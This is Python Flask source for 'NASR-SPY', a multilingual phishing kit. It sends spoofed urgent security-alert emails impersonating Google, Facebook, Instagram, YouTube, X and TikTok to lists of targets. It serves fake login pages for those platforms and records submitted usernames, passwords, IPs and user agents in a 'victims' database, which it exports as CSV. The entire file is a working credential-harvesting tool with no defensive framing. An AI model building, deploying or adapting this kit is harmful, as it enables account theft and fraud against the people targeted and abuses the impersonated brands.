# -*- coding: utf-8 -*-
"""
NASR-SPY v3.5 — Darknetsailor Edition
Realistic Victim Pages + URL Language Sync
"""

import os
import sqlite3
import smtplib
import csv
import io
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.utils import formataddr
from datetime import datetime
from flask import (
    Flask, render_template, request, redirect,
    url_for, session, jsonify, Response, abort
)

app = Flask(__name__)
app.secret_key = os.urandom(32).hex()

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, "nasr_spy.db")

# ============ إعدادات SMTP ============
SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
SMTP_USER = "your_email@gmail.com "
SMTP_PASS = "your_app_password"

# ============ الترجمة (i18n) ============
TRANSLATIONS = {
    "ar": {
        "dir": "rtl",
        "brand_sub": "الهندسة الاجتماعية المتقدمة",
        "brand_name": "Darknetsailor",
        "nav_dashboard": "لوحة التحكم",
        "nav_victims": "الضحايا",
        "nav_export": "تصدير CSV",
        "nav_back": "← رجوع",
        "step1": "اختر المنصة المستهدفة",
        "step2": "إعدادات الحملة",
        "sender_name": "اسم المرسل الظاهر",
        "sender_name_ph": "مثال: فريق دعم Google",
        "sender_email": "إيميل المرسل الظاهر",
        "sender_email_ph": "support@example.com",
        "landing_url": "رابط صفحة الهبوط الخارجي (اختياري)",
        "landing_url_ph": "https://abcd-1234.ngrok-free.app",
        "landing_url_hint": "اتركه فارغاً لاستخدام رابط السيرفر الحالي تلقائياً",
        "custom_msg": "رسالة القالب المخصصة (اختياري)",
        "custom_msg_ph": "اكتب هنا رسالة مخصصة ستظهر داخل قالب الإيميل...",
        "custom_msg_hint": "إذا تركته فارغاً سيُستخدم النص الافتراضي للمنصة",
        "recipients": "قائمة الضحايا (سطر لكل إيميل)",
        "recipients_ph": "victim1@gmail.com\nvictim2@yahoo.com",
        "btn_send": "🚀 إرسال الحملة",
        "preview": "معاينة القالب",
        "preview_ph": "اختر منصة لعرض المعاينة",
        "victims_count": "إجمالي الضحايا المسجلين:",
        "no_data": "لا توجد بيانات بعد. أرسل حملة وانتظر النتائج.",
        "th_platform": "المنصة",
        "th_username": "المستخدم",
        "th_password": "كلمة المرور",
        "th_ip": "IP",
        "th_time": "الوقت",
        "login_title": "تسجيل الدخول إلى",
        "email_label": "البريد الإلكتروني أو رقم الهاتف",
        "email_ph": "أدخل بريدك أو رقم هاتفك",
        "pass_label": "كلمة المرور",
        "pass_ph": "أدخل كلمة المرور",
        "secure_note": "لن نشارك بياناتك مع أي طرف ثالث. جميع الحقوق محفوظة.",
        "success_title": "تم التحقق بنجاح",
        "success_msg": "تم تأكيد حسابك. شكراً لك على الإجراء السريع.",
        "success_close": "يمكنك الآن إغلاق هذه الصفحة بأمان.",
        "time_left": "الوقت المتبقي:",
        "alert_warning": "لديك 5 دقائق فقط لاتخاذ إجراء",
        "email_alert_title": "تنبيه أمني عاجل",
        "email_footer": "⚠ تنبيه أخير: يرجى اتخاذ الإجراء اللازم فوراً لتجنب إغلاق حسابك نهائياً. الوقت ينفد."
    },
    "fr": {
        "dir": "ltr",
        "brand_sub": "Ingénierie Sociale Avancée",
        "brand_name": "Darknetsailor",
        "nav_dashboard": "Tableau de bord",
        "nav_victims": "Victimes",
        "nav_export": "Exporter CSV",
        "nav_back": "← Retour",
        "step1": "Choisir la plateforme cible",
        "step2": "Paramètres de la campagne",
        "sender_name": "Nom de l'expéditeur",
        "sender_name_ph": "Ex: Support Google",
        "sender_email": "Email de l'expéditeur",
        "sender_email_ph": "support@example.com",
        "landing_url": "URL de la page de destination (Optionnel)",
        "landing_url_ph": "https://abcd-1234.ngrok-free.app",
        "landing_url_hint": "Laisser vide pour utiliser l'URL du serveur actuel",
        "custom_msg": "Message personnalisé du modèle (Optionnel)",
        "custom_msg_ph": "Écrivez un message personnalisé qui apparaîtra dans l'email...",
        "custom_msg_hint": "Si vide, le texte par défaut sera utilisé",
        "recipients": "Liste des victimes (une par ligne)",
        "recipients_ph": "victim1@gmail.com\nvictim2@yahoo.com",
        "btn_send": "🚀 Envoyer la campagne",
        "preview": "Aperçu du modèle",
        "preview_ph": "Choisissez une plateforme",
        "victims_count": "Total des victimes :",
        "no_data": "Aucune donnée. Envoyez une campagne.",
        "th_platform": "Plateforme",
        "th_username": "Utilisateur",
        "th_password": "Mot de passe",
        "th_ip": "IP",
        "th_time": "Date",
        "login_title": "Connexion à",
        "email_label": "Email ou numéro de téléphone",
        "email_ph": "Entrez votre email",
        "pass_label": "Mot de passe",
        "pass_ph": "Entrez votre mot de passe",
        "secure_note": "Vos données ne seront pas partagées.",
        "success_title": "Vérification réussie",
        "success_msg": "Votre compte a été confirmé. Merci.",
        "success_close": "Vous pouvez fermer cette page en toute sécurité.",
        "time_left": "Temps restant :",
        "alert_warning": "Vous avez seulement 5 minutes",
        "email_alert_title": "Alerte de sécurité urgente",
        "email_footer": "⚠ Dernier avertissement : Veuillez agir immédiatement pour éviter la fermeture définitive de votre compte. Le temps presse."
    },
    "en": {
        "dir": "ltr",
        "brand_sub": "Advanced Social Engineering",
        "brand_name": "Darknetsailor",
        "nav_dashboard": "Dashboard",
        "nav_victims": "Victims",
        "nav_export": "Export CSV",
        "nav_back": "← Back",
        "step1": "Select Target Platform",
        "step2": "Campaign Settings",
        "sender_name": "Sender Display Name",
        "sender_name_ph": "Ex: Google Support",
        "sender_email": "Sender Email",
        "sender_email_ph": "support@example.com",
        "landing_url": "External Landing URL (Optional)",
        "landing_url_ph": "https://abcd-1234.ngrok-free.app",
        "landing_url_hint": "Leave empty to use current server URL",
        "custom_msg": "Custom Template Message (Optional)",
        "custom_msg_ph": "Write a custom message to appear in the email...",
        "custom_msg_hint": "If empty, default text will be used",
        "recipients": "Victim List (one per line)",
        "recipients_ph": "victim1@gmail.com\nvictim2@yahoo.com",
        "btn_send": "🚀 Send Campaign",
        "preview": "Template Preview",
        "preview_ph": "Select a platform",
        "victims_count": "Total Victims:",
        "no_data": "No data yet. Send a campaign.",
        "th_platform": "Platform",
        "th_username": "Username",
        "th_password": "Password",
        "th_ip": "IP",
        "th_time": "Time",
        "login_title": "Sign in to",
        "email_label": "Email or phone number",
        "email_ph": "Enter your email",
        "pass_label": "Password",
        "pass_ph": "Enter your password",
        "secure_note": "We won't share your data with third parties.",
        "success_title": "Verified Successfully",
        "success_msg": "Your account has been confirmed. Thank you.",
        "success_close": "You can now safely close this page.",
        "time_left": "Time remaining:",
        "alert_warning": "You only have 5 minutes",
        "email_alert_title": "Urgent Security Alert",
        "email_footer": "⚠ Final Warning: Please take action immediately to avoid permanent account closure. Time is running out."
    }
}

def get_lang():
    return session.get("lang", "ar")

@app.context_processor
def inject_globals():
    lang = get_lang()
    return dict(t=TRANSLATIONS[lang], current_lang=lang, is_rtl=(lang == "ar"))

@app.route("/set_lang/<lang>")
def set_lang(lang):
    if lang in ["ar", "fr", "en"]:
        session["lang"] = lang
    return redirect(request.referrer or url_for("index"))

# ============ قاعدة البيانات ============
def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("""
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            platform TEXT NOT NULL,
            username TEXT NOT NULL,
            password TEXT NOT NULL,
            ip TEXT,
            user_agent TEXT,
            created_at TEXT NOT NULL
        )
    """)
    c.execute("""
        CREATE TABLE IF NOT EXISTS campaigns (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            platform TEXT NOT NULL,
            sender_name TEXT,
            sender_email TEXT,
            total INTEGER,
            sent INTEGER,
            created_at TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

init_db()

# ============ قوالب المنصات ============
PLATFORMS = {
    "google": {
        "name": "Google",
        "logo_text": "G",
        "color": "#1a73e8",
        "logo_style": "font-weight:700; color:#4285f4;",
        "alert": {
            "ar": "تم رصد نشاط مشبوه على حسابك. سيتم تعليق الحساب خلال 5 دقائق.",
            "fr": "Activité suspecte détectée. Compte suspendu dans 5 minutes.",
            "en": "Suspicious activity detected. Account suspended in 5 minutes."
        },
        "cta": {
            "ar": "تحقق الآن",
            "fr": "Vérifier",
            "en": "Verify Now"
        },
        "brand_font": "Google Sans, Arial, sans-serif",
    },
    "facebook": {
        "name": "Facebook",
        "logo_text": "f",
        "color": "#1877f2",
        "logo_style": "font-weight:700; color:#1877f2;",
        "alert": {
            "ar": "تم الإبلاغ عن انتهاك على صفحتك. سيتم حذف الحساب قريباً.",
            "fr": "Violation signalée sur votre page. Suppression imminente.",
            "en": "Violation reported on your page. Account deletion imminent."
        },
        "cta": {
            "ar": "إلغاء الحذف",
            "fr": "Annuler la suppression",
            "en": "Cancel Deletion"
        },
        "brand_font": "Helvetica, Arial, sans-serif",
    },
    "instagram": {
        "name": "Instagram",
        "logo_text": "IG",
        "color": "#e1306c",
        "logo_style": "font-weight:700; color:#e1306c;",
        "alert": {
            "ar": "تم رصد محاولة تسجيل دخول غير مصرح بها. أكد هويتك فوراً.",
            "fr": "Tentative de connexion non autorisée. Confirmez votre identité.",
            "en": "Unauthorized login attempt detected. Confirm your identity."
        },
        "cta": {
            "ar": "تأكيد الهوية",
            "fr": "Confirmer l'identité",
            "en": "Confirm Identity"
        },
        "brand_font": "Segoe UI, Arial, sans-serif",
    },
    "youtube": {
        "name": "YouTube",
        "logo_text": "▶",
        "color": "#ff0000",
        "logo_style": "color:#ff0000;",
        "alert": {
            "ar": "قناتك معرضة للإغلاق بسبب مخالفات. تحقق الآن لتجنب الحذف.",
            "fr": "Votre chaîne risque d'être fermée. Vérifiez maintenant.",
            "en": "Your channel is at risk of closure. Verify now to avoid deletion."
        },
        "cta": {
            "ar": "حماية القناة",
            "fr": "Protéger la chaîne",
            "en": "Protect Channel"
        },
        "brand_font": "Roboto, Arial, sans-serif",
    },
    "twitter": {
        "name": "X (Twitter)",
        "logo_text": "𝕏",
        "color": "#000000",
        "logo_style": "font-weight:700; color:#fff;",
        "alert": {
            "ar": "تم تعليق حسابك مؤقتاً بسبب نشاط غير معتاد. أكد هويتك.",
            "fr": "Compte temporairement suspendu. Confirmez votre identité.",
            "en": "Account temporarily suspended. Confirm your identity."
        },
        "cta": {
            "ar": "استعادة الحساب",
            "fr": "Récupérer le compte",
            "en": "Recover Account"
        },
        "brand_font": "Chirp, Arial, sans-serif",
    },
    "tiktok": {
        "name": "TikTok",
        "logo_text": "♪",
        "color": "#000000",
        "logo_style": "color:#000;",
        "alert": {
            "ar": "حسابك تحت المراجعة. سيتم حظره إذا لم تؤكد هويتك.",
            "fr": "Compte en cours d'examen. Banni si non vérifié.",
            "en": "Account under review. Banned if not verified."
        },
        "cta": {
            "ar": "تأكيد الحساب",
            "fr": "Confirmer le compte",
            "en": "Confirm Account"
        },
        "brand_font": "Proxima Nova, Arial, sans-serif",
    },
}

# ============ المسارات ============

@app.route("/")
def index():
    return render_template("dashboard.html", platforms=PLATFORMS)

@app.route("/send_campaign", methods=["POST"])
def send_campaign():
    platform = request.form.get("platform", "").strip()
    sender_name = request.form.get("sender_name", "").strip()
    sender_email = request.form.get("sender_email", "").strip()
    recipients_raw = request.form.get("recipients", "").strip()
    landing_url = request.form.get("landing_url", "").strip()
    custom_message = request.form.get("custom_message", "").strip()
    lang = get_lang()

    if platform not in PLATFORMS:
        return jsonify({"ok": False, "error": "Unknown platform"}), 400
    if not recipients_raw:
        return jsonify({"ok": False, "error": "Empty recipient list"}), 400

    recipients = [r.strip() for r in recipients_raw.splitlines() if "@" in r]
    if not recipients:
        return jsonify({"ok": False, "error": "No valid emails"}), 400

    if not landing_url:
        landing_url = request.host_url.rstrip("/")

    cfg = PLATFORMS[platform]
    
    # إرسال اللغة عبر الرابط لكي تفتح صفحة الضحية بنفس اللغة
    landing_link = f"{landing_url.rstrip('/')}/login/{platform}?lang={lang}"

    subject = f"{TRANSLATIONS[lang]['email_alert_title']} — {cfg['name']}"
    html_body = build_email_html(cfg, landing_link, custom_message, lang)

    sent = 0
    errors = []

    try:
        server = smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=20)
        server.starttls()
        server.login(SMTP_USER, SMTP_PASS)

        for rcpt in recipients:
            msg = MIMEMultipart("alternative")
            msg["Subject"] = subject
            msg["From"] = formataddr((sender_name or cfg["name"], sender_email or SMTP_USER))
            msg["To"] = rcpt
            msg.attach(MIMEText(html_body, "html", "utf-8"))

            try:
                server.sendmail(SMTP_USER, [rcpt], msg.as_string())
                sent += 1
            except Exception as e:
                errors.append(f"{rcpt}: {e}")

        server.quit()
    except Exception as e:
        return jsonify({"ok": False, "error": f"SMTP: {e}"}), 500

    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO campaigns (platform, sender_name, sender_email, total, sent, created_at) "
        "VALUES (?,?,?,?,?,?)",
        (platform, sender_name, sender_email, len(recipients), sent, datetime.utcnow().isoformat())
    )
    conn.commit()
    conn.close()

    return jsonify({
        "ok": True,
        "sent": sent,
        "failed": len(errors),
        "errors": errors[:5],
        "landing": landing_link,
    })

def build_email_html(cfg, landing_link, custom_message, lang):
    t = TRANSLATIONS[lang]
    body_text = custom_message if custom_message else cfg["alert"][lang]
    text_dir = t["dir"]

    return f"""
<!DOCTYPE html>
<html dir="{text_dir}" lang="{lang}">
<head><meta charset="utf-8"></head>
<body style="margin:0; padding:0; background:#f4f4f7; font-family:{cfg['brand_font']};">
  <table width="100%" cellpadding="0" cellspacing="0" style="background:#f4f4f7; padding:40px 0;">
    <tr><td align="center">
      <table width="600" cellpadding="0" cellspacing="0"
             style="background:#ffffff; border-radius:8px; overflow:hidden;
                    border:1px solid #e5e7eb; box-shadow:0 4px 15px rgba(0,0,0,0.05);">
        
        <!-- رأس الإيميل -->
        <tr><td style="background:{cfg['color']}; padding:20px 30px;">
          <span style="font-size:24px; {cfg['logo_style']}">{cfg['logo_text']}</span>
          <span style="color:#ffffff; font-weight:600; font-size:18px; margin-{'right' if text_dir=='rtl' else 'left'}:10px;">
            {cfg['name']}
          </span>
        </td></tr>
        
        <!-- جسم الإيميل -->
        <tr><td style="padding:32px 30px;">
          <h2 style="margin:0 0 16px; color:#111827; font-size:20px;">{t['email_alert_title']}</h2>
          <p style="color:#374151; line-height:1.6; font-size:15px; margin:0 0 24px;
                    white-space:pre-line;">
            {body_text}
          </p>
          
          <!-- تحذير -->
          <div style="background:#fef3c7; border-{'right' if text_dir=='rtl' else 'left'}:4px solid #f59e0b;
                      padding:14px 18px; border-radius:4px; margin:0 0 24px;">
            <p style="margin:0; color:#92400e; font-size:14px; font-weight:600;">
              ⚠ {t['alert_warning']}
            </p>
          </div>
          
          <!-- زر -->
          <div style="text-align:center; margin:30px 0;">
            <a href="{landing_link}"
               style="display:inline-block; background:{cfg['color']}; color:#ffffff;
                      padding:14px 40px; border-radius:6px; text-decoration:none;
                      font-weight:600; font-size:16px;">{cfg['cta'][lang]}</a>
          </div>
          
          <!-- فوتر -->
          <p style="color:#6b7280; font-size:12px; line-height:1.6; margin:24px 0 0;
                    border-top:1px solid #e5e7eb; padding-top:16px;">
            {t['email_footer']}
          </p>
        </td></tr>
      </table>
    </td></tr>
  </table>
</body>
</html>
"""

@app.route("/login/<platform>")
def login_page(platform):
    if platform not in PLATFORMS:
        abort(404)
    cfg = PLATFORMS[platform]
    
    # قراءة اللغة من الرابط، وإذا لم توجد استخدم الإنجليزية
    lang = request.args.get("lang", "en")
    if lang not in TRANSLATIONS:
        lang = "en"
    
    t = TRANSLATIONS[lang]
    return render_template("login_page.html", platform=platform, cfg=cfg, t=t, current_lang=lang, is_rtl=(lang == "ar"))

@app.route("/login/<platform>", methods=["POST"])
def capture_credentials(platform):
    if platform not in PLATFORMS:
        abort(404)

    lang = request.args.get("lang", "en")
    if lang not in TRANSLATIONS:
        lang = "en"

    username = request.form.get("username", "").strip()
    password = request.form.get("password", "").strip()
    if not username or not password:
        return redirect(url_for("login_page", platform=platform, lang=lang))

    ip = request.headers.get("X-Forwarded-For", request.remote_addr) or "unknown"
    ua = request.headers.get("User-Agent", "")[:512]
    ts = datetime.utcnow().isoformat()

    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO victims (platform, username, password, ip, user_agent, created_at) "
        "VALUES (?,?,?,?,?,?)",
        (platform, username, password, ip, ua, ts)
    )
    conn.commit()
    conn.close()

    return redirect(url_for("success_page", lang=lang))

@app.route("/success")
def success_page():
    lang = request.args.get("lang", "en")
    if lang not in TRANSLATIONS:
        lang = "en"
    t = TRANSLATIONS[lang]
    return render_template("success.html", t=t, current_lang=lang, is_rtl=(lang == "ar"))

@app.route("/victims")
def victims_page():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT * FROM victims ORDER BY id DESC").fetchall()
    conn.close()
    return render_template("victims.html", victims=rows)

@app.route("/victims/export")
def export_csv():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT * FROM victims ORDER BY id DESC").fetchall()
    conn.close()

    out = io.StringIO()
    out.write("\ufeff")
    writer = csv.writer(out)
    writer.writerow(["ID", "Platform", "Username", "Password", "IP", "User-Agent", "Time"])
    for r in rows:
        writer.writerow([r["id"], r["platform"], r["username"], r["password"], r["ip"], r["user_agent"], r["created_at"]])

    return Response(
        out.getvalue(),
        mimetype="text/csv; charset=utf-8",
        headers={"Content-Disposition": "attachment; filename=nasr_spy_victims.csv"}
    )

if __name__ == "__main__":
    print("=" * 55)
    print("  NASR-SPY v3.5 — Realistic Edition")
    print("=" * 55)
    print("[*] Local:   http://127.0.0.1:5000")
    app.run(host="0.0.0.0", port=5000, debug=False, threaded=True)
